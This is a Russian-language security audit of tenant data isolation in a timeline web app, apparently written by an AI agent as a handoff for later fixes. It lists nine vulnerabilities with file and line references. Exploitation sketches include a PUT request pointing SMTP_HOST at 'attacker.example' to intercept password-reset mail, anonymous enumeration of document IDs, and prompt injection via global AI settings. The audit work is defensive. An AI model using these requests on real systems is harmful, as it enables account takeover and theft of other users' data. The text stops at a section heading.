# Аудит многопользовательской изоляции данных (DataArea) — Timeline_01

**Дата:** 04.07.2026
**Тип:** read-only security-аудит (изменений в коде НЕ вносилось на момент написания документа)
**Статус:** анализ завершён; исправления не начаты
**Назначение файла:** самодостаточный дамп результатов исследования, чтобы новая агентская сессия (в т.ч. на другой машине) могла продолжить работу СРАЗУ, без повторного изучения кодовой базы. Все выводы ниже лично перепроверены построчным чтением исходников (не только со слов под-агентов).

---

## 0. Исходный запрос пользователя (контекст)

> Изучить: выполнено ли разделение областей данных между пользователями. Могут ли пользователи видеть данные друг друга — как санкционированно, так и через возможные дыры. Могут ли пользователи в интерфейсе запрашивать друг у друга доступ к их областям данных, есть ли flow согласованного предоставления доступа, есть ли возможность отзыва выданных прав (админом или держателем области данных).

## TL;DR

1. **Модель есть** — многопользовательская изоляция через сущность `DataArea` реализована и в целом работает для «нормального» случая.
2. **Управление доступом — только через одного захардкоженного admin'а** (`login === "admin"`). Понятия «владелец области» в модели данных нет вообще (ни `ownerId`, ни аналога) — обычный пользователь **не может** ни при каких условиях выдать/отозвать доступ другому пользователю на «свою» область.
3. **Flow «запросить доступ / пригласить / согласовать / отозвать» между обычными пользователями — полностью отсутствует.** Ни в UI, ни в API, ни в схеме БД, ни в планах (`to-do.md`), ни в изначальном ТЗ (`.prompts/26-05-25 multiuser interface 01.md`). Модель изначально задумана как строго административная (top-down).
4. **Найдено 9 проблем безопасности (V1–V9)**, 4 из них — критичные, включая возможность обычному пользователю прочитать/изменить данные ЛЮБОЙ чужой области (не только «дыра в проверке», а полное отсутствие фильтрации в конкретных, реально достижимых условиях) и полностью анонимный (без логина) доступ к файлам чужих документов.
5. Исправления **не начаты** — этот документ фиксирует диагноз, не лечение. Дальше нужно решить приоритеты и объём работ (см. раздел «Рекомендации» и «Открытые вопросы»).

---

## 1. Архитектура модели DataArea

Файл схемы: `apps/api/src/db/schema.ts` (257 строк, целиком прочитан и проверен).

| Таблица | Ключевые поля | Файл:строка | Примечания |
|---|---|---|---|
| `SysDataAreaTable` | `id, name, description, isPersonal (bool, default false), createdAt` | schema.ts:5-13 | **Нет поля владельца** (`ownerId`/`ownerUserId` отсутствует в принципе). `isPersonal` — атрибут самой области, используется только чтобы запретить её удаление админом (admin.ts:318-321). |
| `SysUserTable` | `id, login (unique), email, passwordHash, defaultDataAreaId FK, aiQuotaTotal/Used, ...` | schema.ts:15-37 | **Нет столбца `role`/`isAdmin`** — роль администратора нигде не хранится как данные. |
| `SysUserDataArea` (composite PK `userId+dataAreaId`) | `canCreate, canRead, canUpdate, canDelete` (bool, default false каждый) | schema.ts:39-54 | Вся матрица прав. Все 4 флага симметричны, никакой иерархии/приоритета между пользователями одной области нет. |
| `SysUserSettingsTable` (PK `userId`) | `currentDataAreaId FK (NOT NULL)` | schema.ts:56-67 | «Текущая» активная область пользователя (куда сохраняются новые записи). |
| `SysExternalLogin` | `userId, provider, providerId` | schema.ts:69-83 | OAuth-привязки, к DataArea не относится. |
| `TimelineTable`, `EventTable`, `TagTable`, `DocumentTable` | у каждой — `dataAreaId: integer(...).references(sysDataAreaTable.id)` | schema.ts:93 (Timeline), 105 (Event), 134 (Tag), 163 (Document) | ⚠️ **FK объявлен БЕЗ `.notNull()`** → `dataAreaId` может быть `NULL`. Это ключевой факт для уязвимости V3 (см. ниже). |
| `EventTimelineLink`, `TagEventLink`, `DocumentEventLink`, `EventDependencyLink` | тоже собственное (nullable) поле `dataAreaId` | schema.ts:121, 149, 179, 240 | Привязка к области — через отдельное поле в каждой таблице, не наследуется автоматически от родителя. |
| `UserPreferences` | `userId, timelineId, visible` | schema.ts:187-196 | Персональная (per-user) настройка видимости шкалы. **Нет `dataAreaId`**. |
| `SysCounterTable`, `AppSettings` | глобальные, без `userId`/`dataAreaId` | schema.ts:198-201, 250-257 | Общесистемные записи, единые для всех пользователей (см. V1). |
| `SysRefreshTokenTable`, `SysAuditLogTable` | `userId, tokenHash/eventType, revokedAt, ...` | schema.ts:203-228 | Про сессии/аудит логинов — к DataArea не относится, но упоминается ниже (аудит прав НЕ пишется). |

**Ключевой архитектурный вывод:** в модели данных физически нет понятия «владелец области данных». Всё управление правами (раздел `SysUserDataArea`) технически равнозначно для всех пользователей области — различие вносится только на уровне API (см. раздел 3): туда может писать исключительно пользователь с `login === "admin"`.

---

## 2. `permissionService.ts` — ядро проверки прав

Файл: `apps/api/src/services/permissionService.ts` (61 строка, приведён целиком).

```ts
export async function getAllowedDataAreaIds(userId: number, action?: Action): Promise<number[]> {
  const conditions = [eq(sysUserDataArea.userId, userId)];
  if (action) conditions.push(eq(sysUserDataArea[action], true));
  const rows = await db.select({ dataAreaId: sysUserDataArea.dataAreaId })
    .from(sysUserDataArea).where(and(...conditions));
  return rows.map((r) => r.dataAreaId);          // ⚠️ может вернуть [] — см. V2
}

export async function checkPermission(userId: number, dataAreaId: number, action: Action): Promise<boolean> {
  const [row] = await db.select().from(sysUserDataArea)
    .where(and(
      eq(sysUserDataArea.userId, userId),
      eq(sysUserDataArea.dataAreaId, dataAreaId),
      eq(sysUserDataArea[action], true),
    )).limit(1);
  return !!row;
}

export async function getCurrentDataAreaId(userId: number): Promise<number> {
  // settings.currentDataAreaId, иначе user.defaultDataAreaId, иначе 0 (безопасный дефолт)
}

export async function getUserIdsWithAccess(dataAreaId: number): Promise<number[]> { ... }
```

- `checkPermission` — точечная проверка, сама по себе корректна и везде, где вызывается на ненулевой `dataAreaId`, работает как задумано.
- `getAllowedDataAreaIds` — строит whitelist для list-запросов. **Возвращает `[]`, если у пользователя нет ни одной строки с нужным флагом `true`.** Это легко достижимо (админ отозвал последнее право; либо изначально выдал только часть флагов). См. V2 — потребители этой функции неправильно обрабатывают пустой список.
- **Admin не имеет автоматического суперправа** внутри `permissionService`/обычных CRUD-роутов (events/timelines/tags/documents) — он подчиняется тем же правилам `SysUserDataArea`, что и все. «Админский bypass» существует ТОЛЬКО в `/api/admin/*` роутах, которые обращаются к БД напрямую, минуя `permissionService`.

### `authenticate.ts` (middleware, `apps/api/src/middleware/authenticate.ts:15-49`)
Читает JWT (`Authorization: Bearer` либо cookie `accessToken`), проверяет `isActive`, кладёт в `req.user = { userId, login, type }`. **В payload нет `isAdmin`/`role`.**

### Admin-гейт (`apps/api/src/routes/admin.ts:18-33`)
```ts
adminRouter.use(authenticate);
adminRouter.use(async (req, res, next) => {
  const [user] = await db.select().from(sysUserTable).where(eq(sysUserTable.id, req.user!.userId)).limit(1);
  if (!user || user.login !== "admin") {
    res.status(403).json({ error: "Требуются права администратора" });
    return;
  }
  next();
});
```
«Админ» = буквально пользователь с логином `"admin"` (единственная строка, а не флаг в БД). Применяется последовательно ко ВСЕМ маршрутам файла (оба `.use()` идут раньше первого `adminRouter.get(...)` на строке 36) — пропусков в защите `/api/admin/*` нет.

---

## 3. Полная карта API endpoints

Легенда «DataArea-проверка»: **Да** — корректно проверяет принадлежность конкретной записи к разрешённой области; **Нет** — проверки нет вовсе; **Частично** — проверка есть, но обходится в определённых, реально достижимых условиях (см. раздел 4).

### `/api/auth` (`routes/auth.ts`)
| Метод | Путь | Auth | Проверка | Файл:строка |
|---|---|---|---|---|
| POST | `/register`, `/login`, `/logout`, `/refresh`, `/verify-email`, `/resend-verification`, `/forgot-password`, `/reset-password` | нет | N/A (создание/логин) | auth.ts:159-511 |
| GET | `/me`, POST `/change-password`, PUT `/profile` | JWT | Да (self) | auth.ts:514-598 |
| GET | `/settings` | JWT | Да, но `availableAreas` фильтруется только по `canCreate=true` (не по `canRead`) | auth.ts:606-649 |
| PUT | `/settings` | JWT | Да — проверяет `canCreate` на целевую область перед переключением | auth.ts:679-721 |
| GET | `/ai-quota` | JWT | Да (self) | auth.ts:652 |

### `/api/admin` (`routes/admin.ts`) — весь файл за `authenticate` + admin-gate
| Метод | Путь | Проверка | Файл:строка |
|---|---|---|---|
| GET | `/users` | N/A (admin видит всех — by design) | admin.ts:36 |
| GET | `/users/:id/data-areas` | N/A | admin.ts:58 |
| PUT | `/users/:id` | N/A | admin.ts:72 |
| GET | `/next-user-code` | N/A | admin.ts:113 |
| POST | `/users/create` | N/A | admin.ts:136 |
| GET/POST | `/data-areas` | N/A | admin.ts:253, 263 |
| PUT/DELETE | `/data-areas/:id` | N/A (запрет удаления `isPersonal`) | admin.ts:281, 305-321 |
| GET | `/data-areas/:id/users` | N/A | admin.ts:331 |
| **POST/DELETE** | **`/user-data-area`** | **Только глобальный admin-gate, БЕЗ проверки «владения» областью** (её и нельзя проверить — поля владельца нет) | admin.ts:355-402 |
| GET/PUT | `/settings` | N/A, корректно заперто admin-gate'ом | admin.ts:404-424 |

### `/api/events` (`routes/events.ts`), всё под `authenticate`
| Метод | Путь | Permission | Проверка | Файл:строка |
|---|---|---|---|---|
| GET | `/` | `canRead` | **Частично** (V2 — пустой allowedIds ⇒ фильтр не применяется) | events.ts:14-24 → eventsService.ts:192-220 |
| GET | `/:id` | `canRead` | **Частично** (V2 применим и здесь — см. ниже) | events.ts:26-38 → eventsService.ts:222-230 |
| POST | `/` | `canCreate` (текущая область) | Да | events.ts:40-52 |
| PUT | `/:id` | `canUpdate`/`canRead` + per-link | **Частично** (V3 — `dataAreaId=NULL` полностью отключает проверку) | events.ts:54-169 |
| DELETE | `/:id` | `canDelete` | **Частично** (V3) | events.ts:171-192 |
| POST | `/:id/ai-summary` | `canUpdate` | **Частично** (V3) | events.ts:196-281 |
| POST | `/:id/dependencies` | `canUpdate` (только на СВОЁ событие) | **Нет** для `depEventId` — см. V6 | events.ts:285-318 |
| PATCH/DELETE | `/:id/dependencies/:depId` | `canUpdate`/`canDelete` на своё событие | Частично (то же, V3) | events.ts:320-371 |

### `/api/timelines` (`routes/timelines.ts`)
| Метод | Путь | Permission | Проверка | Файл:строка |
|---|---|---|---|---|
| GET | `/` | `canRead` | Частично (V2) | timelines.ts:16-23 |
| POST | `/` | `canCreate` | Да | timelines.ts:25-37 |
| PUT | `/:id` | `canUpdate` | Частично (V3) | timelines.ts:39-61 |
| DELETE | `/:id` | `canDelete` | Частично (V3) | timelines.ts:63-84 |
| PATCH | `/:id/visibility` | `canRead` | Частично (V3) | timelines.ts:86-104 |
| POST | `/reorder` | — | **Нет проверки прав вообще** — V7 | timelines.ts:106-115 |

### `/api/tags` (`routes/tags.ts`)
| Метод | Путь | Permission | Проверка | Файл:строка |
|---|---|---|---|---|
| GET | `/recent` | только JWT | **Нет** — глобальная утечка, V5 | tags.ts:12-18 |
| GET | `/` | `canRead` | Частично (V2) | tags.ts:20-28 |
| POST | `/` | `canCreate` | Да | tags.ts:30-42 |
| PUT | `/:id` | `canUpdate` | Частично (V3) | tags.ts:44-61 |
| DELETE | `/:id` | `canDelete` | Частично (V3) | tags.ts:63-80 |

### `/api/documents` (`routes/documents.ts`)
| Метод | Путь | Permission | Проверка | Файл:строка |
|---|---|---|---|---|
| GET | `/?eventId=` | `canRead` (через событие) | Частично (NULL-bypass) | documents.ts:23-39 |
| **GET** | **`/:id/preview`** | **НЕТ `authenticate` вообще** | **Нет** — критично, V4 | documents.ts:41-52 |
| POST | `/` | `canCreate` (через событие) | Частично | documents.ts:54-86 |
| PATCH | `/:id/primary` | `canUpdate` (через `documentEventLink`) | Частично — «осиротевшие» документы обходят проверку, V8 | documents.ts:88-107 |
| DELETE | `/:id` | `canDelete` | Частично, V8 | documents.ts:109-133 |

### `/api/settings` (`routes/settings.ts`) — **глобальные `AppSettings`, НЕ per-user UI-настройки!**
| Метод | Путь | Auth | Проверка | Файл:строка |
|---|---|---|---|---|
| GET/PUT | `/` | только `authenticate` | **НЕТ admin-проверки** — критично, V1 | settings.ts:8-23 |

### `/api/import-export` (`routes/importExport.ts`) — единственное место, где edge-case обработан правильно
| Метод | Путь | Проверка | Файл:строка |
|---|---|---|---|
| GET | `/export` | Да, включая явный `403` при пустом `allowedIds` | importExport.ts:15-57 |
| POST | `/import` | Да, сверяет `existing.dataAreaId === parsedDataAreaId` | importExport.ts:59-75 |

### `/api/pdf` — рендерит PDF из тела запроса, векторов IDOR нет.

---

## 4. Найденные уязвимости (полный разбор)

### 🔴 V1 — КРИТИЧНО: `/api/settings` без admin-проверки → вертикальная эскалация привилегий
**Файл:** `apps/api/src/routes/settings.ts:8-23` (проверено лично, код приведён целиком):
```ts
settingsRouter.get("/", authenticate, async (_req, res, next) => { res.json({ settings: await getSettings() }); });
settingsRouter.put("/", authenticate, async (req, res, next) => {
  const { settings } = settingsUpdateSchema.parse(req.body);
  const updated = await putSettings(settings);
  res.json({ settings: updated });
});
```
Использует тот же сервис (`services/settings/settingsService.ts`), что и корректно защищённый `/api/admin/settings` (admin.ts:404-424), но БЕЗ admin-gate — только `authenticate`. Через `AppSettings` читаются/пишутся `SMTP_HOST/SMTP_USER/SMTP_PASS/SMTP_PORT` (используются `services/auth/email.ts` для писем ВСЕХ пользователей) и `AI_SYSTEM_PROMPT`/`AI_USER_PROMPT_TEMPLATE` (используются `services/aiService.ts` для AI-запросов ВСЕХ пользователей). Схема `settingsUpdateSchema` не ограничивает допустимые ключи.
**Эксплуатация:** любой обычный, только что зарегистрированный пользователь: `PUT /api/settings {"settings":{"SMTP_HOST":"attacker.example",...}}` → все письма подтверждения/сброса пароля системы уходят через сервер атакующего, либо подмена AI-промпта (prompt injection на всех пользователей).
**Причина бага:** путаница «personal UI settings» (viewMode, gridWidth — см. `TimelineApp.tsx`) vs глобальная таблица `AppSettings` — у обеих нет `userId`, разработчик перепутал уровень эндпоинта.
**Направление фикса:** либо добавить admin-gate на `/api/settings` (если это должен быть админский эндпоинт — но тогда он дублирует `/api/admin/settings`), либо (вероятнее, по замыслу) переделать на per-user хранилище (добавить `userId` и работать с `UserPreferences`/аналогом), раз в `TimelineApp.tsx` он используется именно как персональные UI-настройки.

### 🔴 V2 — КРИТИЧНО: пустой `allowedDataAreaIds` ⇒ list-эндпоинты отдают ВСЕ данные системы
**Файл:** `apps/api/src/services/eventsService.ts:213-215` (лично проверено):
```ts
if (allowedDataAreaIds && allowedDataAreaIds.length > 0) {
  conditions.push(inArray(eventTable.dataAreaId, allowedDataAreaIds));
}
const rows = conditions.length > 0
  ? await db.select().from(eventTable).where(and(...conditions))...
  : await db.select().from(eventTable)...   // ⚠️ ВСЯ таблица, без единого фильтра
```
Тот же паттерн — `timelinesService.ts:6-17`, `tagsService.ts:17-26`. Также в `eventsService.ts:222-230` (`getEvent`, для чтения ПО ID):
```ts
if (allowedDataAreaIds && allowedDataAreaIds.length > 0 && row.dataAreaId && !allowedDataAreaIds.includes(row.dataAreaId)) return null;
```
— если `allowedDataAreaIds.length === 0`, всё условие ложно ⇒ строка возвращается ВСЕГДА, независимо от прав.
`getAllowedDataAreaIds()` возвращает `[]`, если у юзера нет ни одной строки `SysUserDataArea` с `action=true` — легко достижимо (админ отозвал последнее право, либо выдал права с `canRead:false`). JWT-сессия при этом не инвалидируется.
**Эксплуатация:** пользователь без единого `canRead`-гранта вызывает `GET /api/events` (или `/api/timelines`, `/api/tags`) → получает буквально ВСЕ записи ВСЕХ пользователей системы.
**Показательно:** в `importExport.ts:17-21` для точно такого же edge-case стоит явный `403` — то есть паттерн защиты известен разработчику, но не продублирован в `events.ts`/`timelines.ts`/`tags.ts`.
**Направление фикса:** в `eventsService.listEvents/getEvent`, `timelinesService.listTimelines`, `tagsService.listTags` — при пустом (но НЕ `undefined`) `allowedDataAreaIds` возвращать пустой результат / 404, а не «фильтр не применён». Разграничить семантику «фильтр не передан» (внутренний вызов) и «фильтр пуст» (у юзера нет доступа) — сейчас оба случая неразличимы (`falsy`/`length===0` смешаны).

### 🔴 V3 — КРИТИЧНО: `dataAreaId = NULL` ⇒ проверка прав пропускается целиком (системный паттерн)
Паттерн во всех мутирующих хендлерах: `if (existing.dataAreaId && !(await checkPermission(...))) { 403 }`. Поскольку `dataAreaId` nullable во всех доменных таблицах (см. раздел 1), при `NULL` условие `existing.dataAreaId` ложно ⇒ **весь блок проверки пропускается**, действие разрешено ЛЮБОМУ аутентифицированному пользователю.
**Затронуто:** events.ts:74 (PUT — вся логика, включая привязки таймлайнов/тегов), 179 (DELETE), 222 (ai-summary), 306/331/357 (dependencies); timelines.ts:48/71/94 (PUT/DELETE/visibility); tags.ts:53/71 (PUT/DELETE); documents.ts:31/60/97/119 (через `getEventDataAreaId`, тоже вернёт `null`, если `event.dataAreaId` пуст).
**Не гипотетика — воспроизводится штатным сидом.** `apps/api/src/db/seed.ts:99-104,108-119` создаёт `timelineTable`/`eventTable` записи БЕЗ поля `dataAreaId` (лично проверено grep'ом — вставки `t1`,`t2`,`e1`,`e2` не содержат `dataAreaId` в `.values({...})`).
**Эксплуатация:** на окружении после штатного `npm run db:seed` ЛЮБОЙ новый самостоятельно зарегистрированный пользователь (права только на свою personal-область) может свободно `PUT`/`DELETE` демо-шкалы «Мировая история»/«Наука и культура» и демо-события — разграничение для них не действует вовсе.
**Направление фикса:** (1) сделать `dataAreaId` `NOT NULL` во всех доменных таблицах + миграция для существующих NULL-записей (проставить дефолтную/Default-область); (2) параллельно исправить сам паттерн проверки — при `dataAreaId === null` трактовать как «требуется admin» или «запрещено всем, кроме создателя», а не «проверка не нужна».

### 🔴 V4 — КРИТИЧНО: `GET /api/documents/:id/preview` — нет ни аутентификации, ни авторизации
**Файл:** `apps/api/src/routes/documents.ts:41-52` (лично проверено):
```ts
documentsRouter.get("/:id/preview", async (req, res, next) => {   // ⚠️ нет authenticate (сравни со строкой 23)
  const url = await svc.getPreviewUrl(Number(req.params.id));
  if (!url) { res.status(404)...; return; }
  res.redirect(url);
});
```
`getPreviewUrl` делает `select().from(documentTable).where(eq(documentId, id))` без всякой проверки владельца/области.
**Эксплуатация:** полностью анонимный запрос `GET /api/documents/17/preview` (без cookie, без `Authorization`) → редирект на реальную ссылку документа №17. Перебором `id=1,2,3...` вытягиваются ссылки/файлы всех документов всех пользователей.
**Направление фикса:** добавить `authenticate` + проверку `canRead` на `dataAreaId` события, к которому привязан документ (аналогично `GET /` в том же файле, documents.ts:23-39).

### 🟠 V5 — ВЫСОКАЯ: `GET /api/tags/recent` — утечка данных между тенантами
**Файл:** `apps/api/src/routes/tags.ts:12-18`. Требует JWT, но `tagsService.getRecentTags()` строит запрос по ВСЕЙ таблице `tagEventLink`/`tagTable` без фильтра по `dataAreaId`/`userId` — топ-12 тегов (имя/цвет/`previewUrl`) по всей системе.
**Эксплуатация:** любой залогиненный пользователь видит имена/цвета/превью тегов из чужих, недоступных ему областей.
**Направление фикса:** добавить параметр `allowedDataAreaIds` (как в `listTags`) и фильтровать.

### 🟠 V6 — ВЫСОКАЯ: `POST /api/events/:id/dependencies` — нет проверки доступа к `depEventId`
**Файл:** `apps/api/src/routes/events.ts:285-318` (лично проверено). Право `canUpdate` проверяется только для события из URL (:id, строка 307); для `body.depEventId` — только проверка существования (строка 295, без фильтра по области). `eventsService.addDependency` создаёт двустороннюю связь и возвращает `depEventName` — реальное имя чужого события — в ответе API; далее оно постоянно отображается в `dependencies[]` при каждом чтении своего события.
**Эксплуатация:** пользователь подбирает/узнаёт `id` чужого события и вызывает `POST /api/events/{своё}/dependencies {depEventId: <чужой>}` → получает название чужого события + создаёт постоянную видимую связь (утечка в обе стороны: у легитимных владельцев события 2 тоже появляется обратная ссылка).
**Направление фикса:** проверять `checkPermission(userId, depEvent.dataAreaId, "canRead")` перед созданием связи.

### 🟡 V7 — СРЕДНЯЯ: `POST /api/timelines/reorder` — нет проверки прав вообще
**Файл:** `apps/api/src/routes/timelines.ts:106-115` (лично проверено). `orderedIds` передаётся в `svc.reorderTimelines()` без всякой permission-проверки.
**Эксплуатация:** авторизованный пользователь может передать ID чужих таймлайнов и поменять их `sortIndex` — IDOR-on-write (порча UX/данных, утечки нет).
**Направление фикса:** отфильтровать `orderedIds` по `getAllowedDataAreaIds(userId, "canUpdate")` перед применением.

### 🟡 V8 — СРЕДНЯЯ: «осиротевшие» документы обходят проверку прав
**Файл:** `apps/api/src/routes/documents.ts:88-107` (PATCH primary), `109-133` (DELETE). Проверка прав — только внутри `if (link) {...}`; если для документа нет строки `documentEventLink` (событие удалено — каскад по `documentEventLink`, но НЕ по `documentTable`), блок с `checkPermission` пропускается целиком.
**Эксплуатация:** после удаления события с вложениями эти вложения становятся доступны для `DELETE`/«сделать основным» любому аутентифицированному пользователю.
**Направление фикса:** хранить `dataAreaId` непосредственно на `DocumentTable` (там уже есть это поле, см. schema.ts:163!) и проверять его напрямую, не полагаясь на существование `documentEventLink`.

### ⚪ V9 — Наблюдение (архитектурный риск, не готовая уязвимость)
`admin.ts:28` — единственный критерий admin: `user.login !== "admin"`. Если аккаунт `admin` ещё не создан (seed не выполнен), первый, кто зарегистрируется через публичный `POST /auth/register` с логином `admin` и подтвердит e-mail, получит полные права администратора (регистрация проверяет только уникальность логина). Также `errorHandler.ts:14-20` возвращает клиенту `err.message` при 500-х — общая гигиена, не специфично для DataArea.

### Что уже сделано ПРАВИЛЬНО (не трогать при фиксах, чтобы не сломать)
- Базовый сценарий IDOR (юзер с правом на область 1 подставляет ID из области 2) корректно блокируется во ВСЕХ «нормальных» случаях (ненулевой `dataAreaId`, непустой `allowedIds`) — events/timelines/tags, включая синхронизацию timeline-/tag-связей внутри `PUT /api/events/:id`.
- `/api/admin/*` последовательно защищён связкой `authenticate` + admin-gate.
- `PUT /api/auth/settings` корректно проверяет `canCreate` перед сменой текущей области.
- `GET /api/import-export/export` — единственное место с явной обработкой пустого `allowedIds` (403).
- `POST /api/import-export/import` — корректно сверяет `dataAreaId` перед апдейтом по составному ключу.

---

## 5. Frontend: как сегодня управляют доступом (только admin, без self-service)

Весь админ-UI — один файл `apps/web/src/admin/AdminPage.tsx` (887 строк), 4 вкладки. Два независимых пути к одному и тому же API (`POST/DELETE /api/admin/user-data-area`):

**Путь А — вкладка «Пользователи» (`UsersTab`, AdminPage.tsx:28-208).** Чекбоксы «есть область / нет» на профиле юзера, `save()` (строки 58-80) при добавлении области всегда выставляет **все 4 флага в `true`** — тонкой настройки здесь нет.

**Путь Б — вкладка «Области данных» → клик по области → `AreaUsersList` (AdminPage.tsx:515-634, лично прочитан целиком).** Это и есть экран «пользователи в области»:
- `GET /api/admin/data-areas/:id/users` → таблица `логин | ☑Read ☑Create ☑Update ☑Delete | ✕`.
- Каждый чекбокс независимо шлёт `POST /api/admin/user-data-area` (`setPerm`, строки 533-546) — тут можно настроить права по отдельности.
- Кнопка «✕» → мгновенный `DELETE /api/admin/user-data-area` (`removeUser`, строки 548-553) — **БЕЗ подтверждения** (в отличие от удаления самой области, где есть `confirm(...)`).
- Добавление пользователя — `<select>` из юзеров, которых ещё нет в области → по умолчанию выдаётся **только `canRead:true`** (строка 557).
- **Изменения прав НЕ пишутся в audit log** — `logAudit` в `admin.ts` не вызывается ни разу (используется только для логин/регистрацию/смену пароля в `auth.ts`).

**Обычный пользователь** может только выбрать одну из СВОИХ уже назначенных областей как «текущую» (`TopBar.tsx:64-76`, `ProfileSheet.tsx:184-197`, оба — простой `<select>` над `GET /api/auth/settings`). Управлять чужим доступом — никак. Список других пользователей/областей ему недоступен в принципе (`adminRouter` целиком заперт под `login==="admin"`).

### UX-риск (важно, не является security-дырой, но влияет на восприятие «чьи данные»)
- Селектор области — это **не фильтр просмотра**, а выбор «куда сохранять новое». Он показывает только `canCreate`-области (auth.ts:624).
- А вот `GET /api/events`/`timelines`/`tags` **объединяют ВСЕ области с `canRead`** (без привязки к «текущей» выбранной) — то есть данные из разных, в т.ч. `canRead`-only областей подмешиваются в общий список НЕЗАМЕТНО, без единого визуального маркера принадлежности записи к области (по всему `apps/web/src/features/**` поле `dataAreaId` нигде не рендерится — grep даёт 0 совпадений).
- Итог: если admin выдал юзеру `canRead`-only на общую область (дефолт при добавлении через `AreaUsersList`), эта область даже не появится по имени в селекторе, но её события/шкалы/теги все равно подмешаются в общий вид без пояснений «откуда».
- `/admin` на клиенте защищён только `AuthGuard` (залогинен ли), не проверкой `isAdmin` — реальной утечки нет (сервер всё равно проверит `login==="admin"`), но обычный юзер увидит пустую/ошибающуюся админку по прямому URL.

---

## 6. Flow «запрос доступа / приглашение / шаринг» — подтверждённо ОТСУТСТВУЕТ

Проверено: полный текст `permissionService.ts`, все роуты, весь `apps/web/src/api/client.ts` (308 строк, единственные методы правки прав — `admin.userDataArea.set/remove`, доступные только admin), схема БД (`SysUserDataArea` не имеет колонки статуса типа `pending/invitedBy/requestedAt`), `docs/GLOSSARY.md` (285 строк, термины invite/share/request отсутствуют), `to-do.md` (пункты «многопользовательский режим»/«авторизация»/«разграничение доступа» отмечены как ВЫПОЛНЕННЫЕ, `[x]`, без продолжения на тему self-service), исходное ТЗ `.prompts/26-05-25 multiuser interface 01.md` (модель изначально задумана строго административной — `POST/DELETE /user-data-area` только admin, никакого peer-to-peer флоу не описано), `test-scenarios/` (только 2 файла — Excel roundtrip и AI-квоты, multi-user isolation не тестируется вообще).

Exhaustive grep (EN+RU) по `apps/`, `packages/`, `docs/`, `.prompts/`, `to-do.md` на `invite|invitation|request.?access|share|grant|revoke|approve|pending|collaborat|owner|member` / `приглаш|запрос доступа|предостав|поделиться|отозв|одобр|участник|владел` — **все совпадения нерелевантны** (JWT refresh-token revocation, OAuth `grant_type`, npm-пакет `@timeline/shared`, `URL.revokeObjectURL()`, React-стейт `pendingDocs`/`pendingHoverRef` для тултипов). Слово `owner` не встречается в репозитории вообще.

**Вывод:** ни рабочего, ни недоделанного, ни закомментированного функционала для того, чтобы обычный пользователь мог сам пригласить/поделиться/запросить/одобрить/отозвать доступ — нет. Это не «баг», а осознанно не спроектированная область (модель admin-only была такой с самого начала, согласно `.prompts/`).

---

## 7. Рекомендации и приоритизация (для следующей сессии)

### Приоритет 1 — закрыть перед любым продакшн-использованием с недоверенными пользователями
1. **V4** (документы без auth) — тривиальный фикс, добавить `authenticate` + `checkPermission`.
2. **V1** (`/api/settings` без admin-gate) — либо запретить не-admin, либо перепроектировать под per-user хранилище (решить, что было задумано).
3. **V2** (пустой allowedIds ⇒ отдаёт всё) — унифицировать с уже существующим правильным паттерном из `importExport.ts` (403 при пустом списке) в `events.ts`/`timelines.ts`/`tags.ts` + сервисах.
4. **V3** (NULL dataAreaId обходит проверку) — сделать `dataAreaId NOT NULL` + миграция сид-данных/существующих записей на явную область; пересмотреть паттерн `if (existing.dataAreaId && ...)`.

### Приоритет 2
5. **V5** (утечка тегов в `/recent`) — добавить фильтр по allowedDataAreaIds.
6. **V6** (dependencies — чужие события) — добавить проверку `canRead` на `depEventId`.

### Приоритет 3
7. **V7** (reorder без прав), **V8** (осиротевшие документы — использовать собственный `dataAreaId` из `DocumentTable` вместо связи через событие).
8. Audit log для изменений `SysUserDataArea` (сейчас изменения прав нигде не логируются).
9. `confirm()` перед `removeUser` в `AreaUsersList` (случайный клик = мгновенный необратимый отзыв доступа).

### Отдельный вопрос архитектуры (не «баг», а решение продукта)
Нужен ли self-service flow «запросить доступ / пригласить / поделиться областью между обычными пользователями»? Сейчас это принципиально admin-only модель. Если фича нужна — потребуется:
- добавить в `SysUserDataArea` (или отдельную таблицу) статус заявки (`pending/approved/rejected`, `requestedAt`, `respondedBy`);
- либо ввести понятие «владелец области» (поле `ownerId` в `SysDataAreaTable` или отдельная роль в `SysUserDataArea`), чтобы не-admin тоже мог управлять правами на область, которую сам создал;
- спроектировать API (`POST /api/data-areas/:id/access-requests`, approve/reject) и UI (уведомления/список заявок).
Это НЕ было реализовано и НЕ было даже задумано в исходном ТЗ — потребует отдельного проектирования с нуля.

---

## 8. Открытые вопросы к пользователю (нужно решение перед началом фиксов)

1. Нужен ли self-service flow доступа между пользователями, или устраивает текущая admin-only модель (просто закрыть найденные дыры)?
2. `/api/settings` — что это задумано: персональные UI-настройки (тогда нужен `userId`) или админский конфиг (тогда просто добавить admin-gate, но тогда зачем он дублирует `/api/admin/settings`)?
3. Приоритет исправлений — начинать строго по критичности (V1→V4 сначала) или есть отдельные бизнес-приоритеты?
4. Нужна ли миграция существующих демо/прод-данных с `dataAreaId=NULL` на конкретную область при переходе на `NOT NULL`, или это тестовое окружение, которое можно пересоздать через `db:seed`?

---

## 9. Параллельный аудит найден в `.prompts/04-07-26 data-isolation-audit.md`

Во время составления этого документа в репозитории обнаружился **ещё один** независимый отчёт на ту же тему: `.prompts/04-07-26 data-isolation-audit.md` (создан с разницей в ~48 секунд от момента записи этого файла — то есть буквально во время данной сессии). Судя по всему, это результат параллельной работы другого инструмента/агента над тем же репозиторием (в проекте есть папка `.cursor/`, т.е. используется Cursor) — не моя собственная генерация.

**Пересечение находок** (независимое подтверждение) — оба документа сходятся по file:line на: V3 (NULL `dataAreaId` обходит проверку, events.ts:74/306), V4 (документы без auth, documents.ts:41), V5 (утечка тегов, tags.ts:12-18), V6 (dependencies без проверки `depEventId`, events.ts:285-318), V7 (reorder без прав, timelines.ts:106-114), V8 (осиротевшие документы, documents.ts:109-133).

**Расхождения — важно учитывать, если будете свapping/объединять документы:**
